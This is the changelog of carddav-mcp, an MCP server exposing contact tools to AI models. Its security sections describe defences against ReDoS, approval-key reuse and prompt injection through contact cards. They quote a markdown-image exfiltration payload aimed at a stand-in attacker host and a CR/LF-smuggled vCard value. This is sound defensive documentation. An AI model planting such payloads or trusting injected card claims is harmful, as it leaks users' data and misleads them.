# Changelog

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

<!-- The release workflow extracts the section of the version being tagged with
     awk, matching "## [x.y.z]". Keep that heading shape exactly. -->
<!-- The docs site includes everything between these markers. Keep the end
     marker last in the file so the link definitions come along. -->
<!-- #region changelog -->

## [Unreleased]

## [0.3.0] - 2026-12-22

### Fixed

- Discovery gave up when the configured root answered 403, 404 or 405, instead
  of trying `/.well-known/carddav`. A network failure, on the other hand, was
  taken for "not here" and could leave the server without address books until it
  was restarted.
- Changing a vCard 4.0 card that already had a `REV` was reported as an error
  although it had been written.
- Group members whose UID is stored as `urn:uuid:…` (vCard 4.0) or contains a
  colon (Apple's `…:ABPerson`) were not resolved, not removed, or written as a
  broken reference.
- Changing one part of a name escaped the commas of the others and dropped the
  parameters of `N`; the same parameters were dropped from `ORG`.
- Changing `addresses` lost types, labels and the preferred flag, also of an
  address passed back unchanged.
- An email, phone or URL passed back as `get_contact` showed it was not always
  recognised: it lost its label, and a URL its stored credentials.
- A bare carriage return in a group's note, or in `raw_vcard`, was stored as is,
  where other readers take it for a new line of the card.
- `move_contact` left the contact in both books when the server sent no usable
  ETag. All write tools now refuse such a card, and a read-only book, before
  asking.
- `list_changes` could not go past 500 entries, said both to keep and not to
  keep the token, returned a token with `&` still escaped, and did not say when
  the server had cut its answer short.
- The first `list_changes` of a book listed cards deleted long ago (Radicale).
- `create_contact` and `update_contact` on a vCard 4.0 card answered with an
  incomplete or missing birthday or anniversary; the stored card was right.
- `get_contact` refused a card with a photo past 1 MiB, and cut a note at 2000
  characters while naming itself as the way to read the rest.
- `export_contacts` could not export a book past 16 MiB, nor get past one card
  too large for an answer.
- A phone number typed with spaces (`089 123456`) did not find `+49 89 123456`,
  and `+49 (0)89 …` was not found by its international form.
- `equals` on `N`, `ORG` or `ADR` did not match a single component.
- A search falls back to listing when the server answers `supported-filter`.

### Changed

- **`types` and `preferred` are left out where the card states none**, and
  listings leave out `revised` and `photo`.
- `list_changes` takes an `offset`; `addresses` accept `types` and `preferred`.
- `export_contacts` of a book fetches only the cards of the page.
- `create_group` without members no longer reads the whole address book twice.
- A birthday without a year on a vCard 3.0 card carries `X-APPLE-OMIT-YEAR`, so
  clients do not show 1604.
- `update_contact` says when a name changed and the displayed name did not.
- Shorter tool schemas, which every session pays for.
- Updated all dependencies and GitHub Actions.
- The Radicale integration suite runs in the dev container (`CARDDAV_TEST_URL`).

## [0.2.0] - 2026-12-22

### Fixed

- `update_group` deleted members that are not cards (`mailto:`) on any change,
  without counting them.
- `move_contact` out of a read-only book left the contact in both books.
- Changing `organization` or `department` dropped further `ORG` units.
- Replacing `emails`, `phones`, `urls` or `instant_messaging` lost labels,
  several types and the preferred flag.
- A listing trimmed to fit the size ceiling reported the untrimmed `count` and
  named an `offset` that skipped entries.
- `search_contacts` was not sorted by name, so pages could overlap.
- Groups showed `member_count: 0` in `list_contacts`.
- The placeholder birth year 1604 was reported as a year.
- A date search could match across the year and month (`1204` found April 2012).

### Changed

- **Results are compact JSON.**
- **Listings leave out `etag`, `uid`, `version` and `partial`**, and
  `address_book` when only one book was listed. `get_contact` has them.
- Phone numbers are matched by digits, whatever the spacing or prefix.
- `list_groups` and `export_contacts` take an `offset`, so a book of more than
  500 cards can be exported in full.
- `emails`, `phones`, `urls` and `instant_messaging` accept `types` and
  `preferred`.
- `get_server_info` no longer reads the whole first address book to probe it.
- Several address books are queried in parallel, and an export by id uses
  `addressbook-multiget`.
- `list_contacts` no longer claims to report whether a photo is present.

### Security

- Updated `cross-spawn`, `ws`, `vite` and `supergateway` (4.5.0) for published
  advisories.
- Moved the `node:26-alpine` base image to its current build and
  upgraded its `busybox` (CVE-2026-124747).
- The image is scanned before it is pushed.

### Added

- **`search_contacts` takes a `where` filter.** Conditions are
  `{field, op, value}` with `op` one of `contains`, `equals`, `starts_with`,
  `ends_with`, `exists` or `missing`, grouped as `all` (every one), `any` (at
  least one) and `none` (no one). Any property the server names can be used —
  `BDAY`, `ANNIVERSARY`, `URL`, `IMPP`, `TITLE`, `NOTE`, `ROLE` … — where the
  old `fields` list stopped at ten. `query` and `where` can be combined.
  What the wire format can say is sent to the server (`allof` or `anyof`
  filters, `is-not-defined`, `match-type`); a negation or a date comparison
  is not, and `matched_with` reports `server-prefilter` or `client-filter`
  for those. Whatever comes back is always checked again here.
- **A date is compared as digits.** `{field: "BDAY", op: "contains",
value: "0415"}` finds 15 April whether the card says `19900415`, `1990-04-15`,
  `--0415` or `--04-15`. Dates are never sent to the server as text, because
  the stored spelling differs between clients.

- **`list_contacts` and `search_contacts` show the birthday and the
  anniversary.** They were only visible through `get_contact`, so finding a
  birthday meant fetching every card. Both are small, so they are always
  there.
- **`include` on `list_contacts` and `search_contacts`** adds `urls`,
  `addresses`, `impp` or `all` per contact, and retrieves only those from the
  server. Left out, a listing stays as narrow as before.
- **`offset` on both**, so the next page is a call instead of a larger
  `limit`, and **`total`** in the answer: how many matched before `limit` and
  `offset`. Search results are now sorted by name, as listings were, so a
  page boundary means something.

- **`upcoming_dates`, a new read tool.** Birthdays and anniversaries inside a
  window — `from` (default today) plus `days` (default 7, counting `from`) or
  `to` — sorted by date, with the age or the years when the card states a
  year. CardDAV has no date filter and a birthday is stored in four
  spellings, so the server is only asked for cards that have the date and the
  calendar arithmetic runs here: month and year ends, and 29 February, which
  is observed on 28 February in a year without one (`shifted_from` says so).
  The year 1604, which clients use for "no year", is not reported as a birth
  year. Today is read in the process's `TZ`, which the answer names. The tool
  is **not** part of the `essential` preset, and with `CARDDAV_ALLOW_TOOLS`
  set it is registered only when named.

- **The Streamable HTTP image requires a bearer token.** `MCP_API_KEYS` takes
  one or more comma-separated tokens; `/mcp` answers 401 without
  `Authorization: Bearer <token>`, and `/healthz` stays open for the probes.
  The container refuses to start without the variable unless
  `MCP_ALLOW_NO_AUTH=true`, so it cannot run open by accident. This is a
  breaking change for a deployment of this image that relied on the network
  policy alone: set `MCP_API_KEYS`, or the opt-out, before upgrading.

### Changed

- **`query` is split into words and every word must match**, in any of the
  searched fields, so "Laura Meier" finds a card stored as "Meier Laura".
  Every card a phrase matched still matches. `query` is now optional when
  `where` is given.
- `matched_with` can also be `server-prefilter`.
- The HTTP image's gateway moves to supergateway 4.3.0 with zod overridden to
  4.x, which clears the high-severity advisories in the pinned 4.2.1 tree
  (MCP SDK request limits and message routing, zod memory exhaustion) that
  failed the container scan. Development dependencies are brought up to date.
- The truncation note names the `offset` of the next page.
- Require Node.js 24 or newer. CI tests the latest 24 and 26 LTS releases; Node 22 is no longer supported.

- **CI and publishing follow the fork.** Removed the `publish` job that pushed
  to the upstream author's registry (`ghcr.io/ni-c/carddav-mcp`) and failed on
  every push to `main`, the npm and MCP-registry release, and the
  `dependency-review` job, which needs the dependency graph that a fork does not
  have; `npm audit`, the container scan and Dependabot cover the tree. A
  release tag now creates a GitHub release from this changelog and builds the
  image under its own version (`X.Y.Z`, `X.Y`, `latest`); a push to `main`
  builds only `main` and `sha-<commit>`, so a version tag is no longer
  overwritten by later commits. Dependabot also watches `docker/mcp-http`. The
  docs workflow, which published to the upstream project's domain, is removed;
  `docs/` stays, because the tool reference is checked against the catalogue by
  a test.

### Fixed

- **A match on a property the listing does not fetch is no longer dropped.**
  `search_contacts` accepted `NOTE` and `ROLE` but re-checked results against a
  card that did not carry them, so the local pass discarded every server match
  on them. The search now retrieves the properties it searches on.

## [0.1.4] - 2026-10-22

### Fixed

- **Every value of a comma-separated property is read, not only the first.**
  ical.js splits a multi-value property on its unescaped commas while parsing,
  and the readers asked it for the first value, so a card holding
  `CATEGORIES:Handwerker,Zubau` was listed, fetched and searched as if it said
  `Handwerker` alone (#34). A client that edits `categories` and writes the
  list back would have deleted the rest. The same reader cut `NICKNAME:Bob,Rob`
  to `Bob` in both vCard versions, and a vCard 3.0 `NOTE` written with an
  unescaped comma — ical.js treats `NOTE` as multi-valued in 3.0 — up to that
  comma. `search_contacts` now finds a contact by any of its values. Stored
  cards were never changed by this.
- **An escaped comma stays inside its category.** `CATEGORIES:Smith\, Jones,law`
  is two categories, `Smith, Jones` and `law`, which is how the vCard grammar
  reads it and how `categories` writes it. It came back as `Smith` and
  `Jones`, with `law` lost to the bug above.

## [0.1.3] - 2026-09-08

### Fixed

- **A card wrapped in `<![CDATA[…]]>` is read instead of counted as
  unreadable.** `address-data` is a `stopNodes` entry, so the parser hands back
  its raw source rather than its text — and the XML packaging comes with it.
  Open-Xchange (mailbox.org) wraps the card, so every card arrived beginning
  `<![CDATA[BEGIN:VCARD` and no vCard parser would touch it: an address book of
  79 cards listed as empty, with a note saying 78 could not be parsed. The
  sections are now taken off and joined, including the split a server has to
  make around a card containing `]]>`. Entity references **inside** a section
  are left alone, because that is what a CDATA section means: a note that says
  `&amp;` says five characters, and it used to arrive as one.
- **An indented response is read too.** `trimValues` does not reach a stop
  node, so a server that pretty-prints its XML handed over
  `\n        BEGIN:VCARD…`, and a vCard has to start at `BEGIN:`. Leading and
  trailing whitespace is packaging as much as the CDATA markers are.

### Changed

- **A CR or LF reference is decoded only where a real newline follows it.**
  sabre/dav encodes the vCard's own line endings as `&#13;` and has to: XML
  normalises a raw CR to LF on the way in, so escaping it is the only way to
  keep it. That shape — the reference immediately before the newline it stands
  for — is now the whole of the exception. A reference smuggled into a _value_
  has no real newline behind it, so `FN:harmless&#13;&#10;EMAIL:x@y.z` stays
  literal and invents no second property. The relaxation used to cover both
  code points everywhere in the card. caldav-mcp applies the same rule to
  `calendar-data`; the two servers disagreed here, and only one of them could
  have been right.
- `mcp-tool-allowlist` 0.2.2.

## [0.1.2] - 2026-09-07

The follow-ups from the caldav-mcp review of the same week, applied to the
sibling: the same guard shape, the same property, one function moved to the
library it belongs to.

### Fixed

- **`list_groups` survives a card that shapes badly.** The parser is lazy: a
  value it cannot decode throws on the read, not on the parse. `list_contacts`
  has guarded parsing and shaping together since 0.1.1; `list_groups` guarded
  the parse only, so one such card took the whole listing down where an
  unparseable one was merely counted. Shaping now happens inside the same
  per-card guard and joins the same count, and the note says "could not be
  read" rather than "could not be parsed" because it now covers both. The
  three other places that guarded the parse alone — the local re-filter behind
  `search_contacts`, the group scan, and the member index — read the card
  inside the guard as well.

### Changed

- `orderedResourceKey` comes from mcp-approval 0.8.2 instead of a local copy.
  Same function, same NUL-and-index prefix, one home. mcp-approval 0.8.1 also
  made a sealed dialog answer single-use; this release carries that pin.

### Added

- A property test over the shape layer: for any card that parses, with any
  value in any of the thirty-one properties this server reads, in either vCard
  version, shaping does not throw, the result validates against the output
  schema, and nothing it returns carries a raw control character. The examples
  in the other files cover the values that were tried; this states the
  contract over every value the generator can spell.

## [0.1.1] - 2026-09-06

A security review of 0.1.0 — every module, the tests, the workflows and the
image — with the findings fixed rather than reported. Nothing here needed a
protocol change; every fix is behind the same seventeen tools.

### Security

- **Two quadratic regular expressions on text a card author or the server
  chooses.** `base64Bytes` measured a `PHOTO`'s padding with `/=*$/`, which is
  retried from every position of a run of `=` — 80 000 of them cost two
  seconds in `get_contact`, a card at the 1 MiB read ceiling cost minutes, and
  anyone with write access to a shared address book can store one. The same
  shape in `resourceNameOf` (`/[^/]*$/`) ran on every `<D:href>` of every
  listing, so one response with a long segment held the process for as long as
  the server liked. Both are `lastIndexOf` now, `normalisePath` and
  `resourceUrl` had the same pattern and are loops, and an href longer than
  8 KiB is dropped by the multistatus parser before anything walks it. A test
  file times each of them at its maximum size.
- **A prototype key in `PHOTO;TYPE=` crashed every listing the card was in.**
  `mediaTypeOf` looked the format up in an object literal, so `TYPE=constructor`
  returned `Object` itself where a string was promised, and the projection threw
  `input.normalize is not a function` out of `list_contacts`, `search_contacts`
  and `get_contact` — outside the guard that skips an unparseable card. The
  lookup uses `Object.hasOwn`, and a card that parses but cannot be shaped is
  now counted and skipped like one that does not parse.
- **Approval keys are bound to positions.** `setResourceKey` sorts its targets,
  which is right for a set and wrong for a tuple: `update_group` spelled the
  name and the note identically, so a token issued for `{name: "Team", note:
"internal"}` also executed `{name: "internal", note: "Team"}`, and
  `move_contact` listed source and destination together, so an approval to move
  a card from Work to Private also authorised moving a card of the same name
  from Private to Work. Every key is built with `orderedResourceKey`, which
  prefixes each part with its index.
- **`delete_contact` no longer deletes a group card**, `move_contact` no
  longer moves one, and a `raw_vcard` that is a group is refused by
  `create_contact` and `update_contact`. The first made `delete_group` a
  capability that `CARDDAV_DENY_TOOLS=delete_group` did not remove; the second
  left a group whose every member was unresolvable under a dialog that said
  "move a contact"; the third turned a contact into a group under "replace a
  contact card". All four refuse before anybody is asked.
- **`CARDDAV_ADDRESSBOOKS` entries are no longer quoted verbatim.** An entry
  that matched nothing was printed in full — to stderr, which is the MCP
  client's log, and into the `list_address_books` answer, which is the
  model's context — and an entry that matches nothing is exactly what a token
  pasted into the wrong line looks like. A path, a URL or a short segment name
  is quoted; anything else is described by its length. The startup warning
  about unencoded paths escapes the characters it fires on, and the
  `ELICITATION` and `CARDDAV_MAX_CONTACTS` diagnostics cut and escape what they
  were given.
- **`export_contacts` defuses its text channel.** Both channels carried the
  stored bytes, so a `NOTE` of `![…](https://attacker/x.png?d=…)` came back for
  a client to render and fetch. `structuredContent` is still the byte-exact
  export; the text block is a fenced, datamarked rendering with invisible
  characters removed and image markers broken, says so on its first line, and
  carries the injection warning.
- **Server-chosen strings in unmarked answers are cleaned.** `get_server_info`
  reported the principal and home hrefs raw beside the header tokens it had
  been careful about, and a path segment of `![leak](https://…)` survives
  `new URL()`; `list_changes`, `delete_contact` and `delete_group` reported the
  collection path raw in this server's own voice; the address book `url` was
  raw in `list_address_books`. All go through the short-text cleaner.
- **The fenced text block is measured against the result budget.** It was a
  third channel beside the two the budget measured, so a card just under the
  ceiling went out at roughly three times it. The budget can also drop from an
  array one level down now, so `get_group` on a large group is shortened
  rather than refused.
- **An upstream error body is quoted on one line, labelled and short**, with
  the DAV precondition element name capped — a server could put two thousand
  characters with line breaks into the one answer that carries no untrusted
  marker. The body is read _after_ the status is decided and under its own
  small ceiling, so a two-megabyte login page with a `401` reports the `401`
  and the credentials hint instead of "the answer was larger than … bytes".
- **A refused login is remembered for ten seconds.** Every request
  authenticates, and a model that reads "authentication refused" retries a
  tool annotated cheap and read-only; hosted providers lock an account after a
  handful of failed logins. The same refusal is repeated from memory inside the
  window, and says so.
- **A server ETag with a control character, or longer than a kilobyte, is
  treated like a weak one.** It went into `If-Match` unchecked, undici refused
  the header, and every write to that card failed as `fetch failed` for as
  long as the server kept sending it. The write path now refuses with its
  usual sentence about a missing guard.
- **A refused redirect is explained.** undici's `unexpected redirect` reached
  the model as `fetch failed`; the error now says the server redirected, that
  carddav-mcp does not follow one, and that `CARDDAV_URL` should name the
  address the server redirects to.
- **Discovery is bounded.** The registry keeps at most 256 address books and
  reports the overflow; a collection listed outside the home it was listed
  from is dropped, the way a card listed outside its collection already was.
- **`get_contact_photo` hands over nothing it cannot name.** Bytes that are not
  JPEG, PNG, GIF or WebP used to go out as an `image` block labelled
  `application/octet-stream`; they are refused with a sentence.
- **URL-shaped fields lose their userinfo.** `URL`, `IMPP`, a `PHOTO` stored as
  a link and a group's `MEMBER` reference can carry `user:password@`, and only
  `CARDDAV_URL` was redacted.
- **The publish job installs with `--ignore-scripts`.** It is the one job that
  holds an npm publishing token, and it ran every dependency's install hook
  while holding it; the audit job and the Dockerfile already installed this
  way. `actions/dependency-review-action` runs on pull requests, and the
  GitHub release is created with `--verify-tag`.
- **The runtime image drops yarn and the lockfile.** npm and corepack were
  already removed; yarn was not, and the lockfile is an inventory of the
  dependency tree that nothing in the image reads.
- `mcp-approval` 0.8.1: a sealed request state is single-use, so an answer to a
  confirmation dialog cannot be presented twice.

### Changed

- `sync_token` is validated on the way in with the same rule as on the way out
  (a URI, at most 512 characters), and `list_address_books` returns it
  verbatim or not at all — it used to clean it, which cut a long token with an
  ellipsis and broke the next sync against a server doing nothing wrong.
- `raw_vcard` refuses control characters other than line breaks, and a date
  has to exist: the 31st of February is refused, a yearless 29th is not.
- oxlint's `suspicious` category is on, `target` is ES2023 for `toSorted()`,
  and the coverage thresholds rose to 95 / 87 / 96 / 96.
- `docs/reference/tools.md` is written by hand again. It used to be generated
  from the registered tools, which kept it in step with the code at the price of
  a page nobody could edit: `--check` compared it byte for byte, so every line
  had to be derivable and a paragraph about how an endpoint really behaves had
  nowhere to go. A test now asserts what the generator guaranteed — the page
  documents exactly the tools that exist, marks exactly the `essential` preset,
  and marks exactly the tools that ask a person first — and leaves the prose to
  a person.
- `icon-512.png` is generated by `svg-asset-set` 0.3.0 from the favicon rather
  than rendered by hand, so `npm run assets:check` covers it and it cannot
  drift from the icon the docs site serves.

### Added

- A test asserting the server warns about untrusted content in `instructions`,
  the one channel a model reads before it calls anything.
- The Glama badge, now that the listing exists. Eleventh and last but one in
  the row, which is the full set.

### Fixed

- `hintFor` explains a `valid-sync-token` refusal: drop the token and start
  over without one.
- `get_group` reports how many cards in the book share a UID and resolves the
  first the server listed, instead of silently re-pointing a member at the
  last.
- The sanitisers cut their input before defusing image markers, which
  expanded two characters into thirty-one over the whole input first.
- `writeAddress` folds line breaks like every other serialiser, and the four
  reads that bypassed `propertyValue` go through it.
- The error message that refuses a group where a contact was meant no longer
  names a tool the `essential` preset does not register.
- The fake CardDAV server in the unit suite records request headers, refuses
  a PUT or DELETE without a guard, and can issue weak or malformed ETags,
  answer 412, and fail a scripted request — so the write guards are proven on
  the wire rather than assumed.
- Two overlapping labels in the architecture diagram. `PROPFIND · REPORT · PUT`
  was about 150px on one line in a 100px gap, so it was drawn across the right
  edge of the carddav-mcp box and into the CardDAV box, on top of the text
  already there; the three verbs are stacked now. `Radicale, Baikal, Nextcloud,
…` overflowed both edges of its own box and is on two lines.

## [0.1.0] - 2026-09-06

### Added

First release. An MCP server for CardDAV: 17 tools over contacts, groups and
photos, on any server that speaks the standard.

- **17 tools**, 10 read and 7 write. `CARDDAV_READ_ONLY=true` leaves the write
  tools unregistered rather than failing them, so they do not appear in
  `tools/list` at all.
- **A listing is cheap and says so.** `list_contacts` retrieves only the
  summary properties, which is the difference between a few kilobytes and
  several megabytes once inline photos are involved — and every entry it
  returns is marked `partial`, because a card retrieved that way is missing
  everything not asked for. The write path never accepts one: it issues its own
  `GET` for the card it is about to replace, every time.
- **Writes are read-modify-write over the parsed card**, never a document
  rebuilt from the fields this server models. An `X-` property some phone wrote
  in 2014, a photo nobody mentioned and every parameter survive an edit because
  they are never touched. Guarded with `If-Match` from the same read; never
  `If-Match: *`; a weak ETag is refused rather than dropped.
- **Both group conventions.** vCard 4's `KIND:group` with `MEMBER`, and Apple's
  `X-ADDRESSBOOKSERVER-KIND` on top of vCard 3 — which is what Apple Contacts,
  Nextcloud and most of the installed base actually store. Both are read; the
  one written follows whatever the address book already uses, because a group
  in the other convention is invisible in the client the person is looking at.
- **A search is one request, not one per field.** RFC 6352 gives `<C:filter>` a
  `test` attribute defaulting to `anyof`, so several properties are matched in
  a single `addressbook-query`. Whatever comes back is checked again locally,
  because a server that filters only partially is indistinguishable from one
  that matched properly, and the result says which path it took.
- **Birthdays keep the year they have, and no more.** `BDAY:--0415` means "15
  April, year unknown", which is what a phone writes when the year was never
  entered and a large share of real birthdays look like. It is reported as
  `{month, day}` rather than mapped to nothing or given an invented year.
- **`CARDDAV_ADDRESSBOOKS` fences the server to named address books**, enforced
  where an id is decoded rather than at the edge of each tool, so no tool can
  forget it — including a group membership change, which is the one place a
  fenced-off path could otherwise be named. A listing reports how many
  collections it withheld instead of quietly being shorter.
- **Ids are opaque and carry no origin.** The host is rebuilt from
  `CARDDAV_URL` on every decode, so a forged id cannot point this server at
  another server. Every join of a collection URL and a card name is checked on
  the **resolved** path: checking the name for a literal `/` is not the same
  check, because the URL parser normalises `%2E%2E` and treats a backslash as a
  separator.
- **Contacts are treated as text a stranger wrote**, because an address book
  rarely is written only by its owner — cards arrive by import from a phone, by
  sync from a directory, and from anyone with write access to a shared book.
  Names, organisations and notes are fenced with a per-call nonce and marked
  line by line; invisible and directional characters are removed; markdown
  image syntax is defused. Two of the injection shapes reported are specific to
  an address book, and the second is the reason contacts are worth attacking at
  all: a card asserting that somebody's number or account has changed does not
  need the model to run a tool, only to be believed.
- **Nothing this server says quotes card content.** Not the approval dialogs,
  not the error messages. Every value an error repeats is escaped, collapsed to
  one line and cut first, because an error reaches the model in the server's
  own voice, outside any fence.
- **Photos are reported, not delivered.** `get_contact` says a photo is there,
  its type and its size; `get_contact_photo` returns the bytes as an image when
  asked for by name. A photo stored as a URI is reported and never fetched —
  that address was chosen by whoever wrote the card.
- **It never fetches an address somebody else chose.** No tool takes a URL.
  Links returned by the server are pinned to the configured origin and refused
  if they carry credentials or a scheme this server does not speak — checked
  again at the point the credentials would leave the process.
- **`CARDDAV_ALLOW_PLAINTEXT`.** A plain `http://` URL to a host that is not
  loopback refuses to start instead of printing a warning that a stdio
  deployment never shows. The switch lifts the refusal and is read strictly,
  like `CARDDAV_INSECURE_TLS`.
- Bearer or Basic authentication, RFC 6764 discovery from a server root or a
  collection URL, RFC 6578 `sync-collection` as `list_changes`, and a raw vCard
  export that keeps the properties this server does not model — because an
  export that dropped them would be a backup that silently loses data.

[0.3.0]: https://github.com/stkr22/carddav-mcp/releases/tag/v0.3.0
[0.2.0]: https://github.com/stkr22/carddav-mcp/releases/tag/v0.2.0
[0.1.4]: https://github.com/ni-c/carddav-mcp/releases/tag/v0.1.4
[0.1.3]: https://github.com/ni-c/carddav-mcp/releases/tag/v0.1.3
[0.1.2]: https://github.com/ni-c/carddav-mcp/releases/tag/v0.1.2
[0.1.1]: https://github.com/ni-c/carddav-mcp/releases/tag/v0.1.1
[0.1.0]: https://github.com/ni-c/carddav-mcp/releases/tag/v0.1.0

<!-- #endregion changelog -->
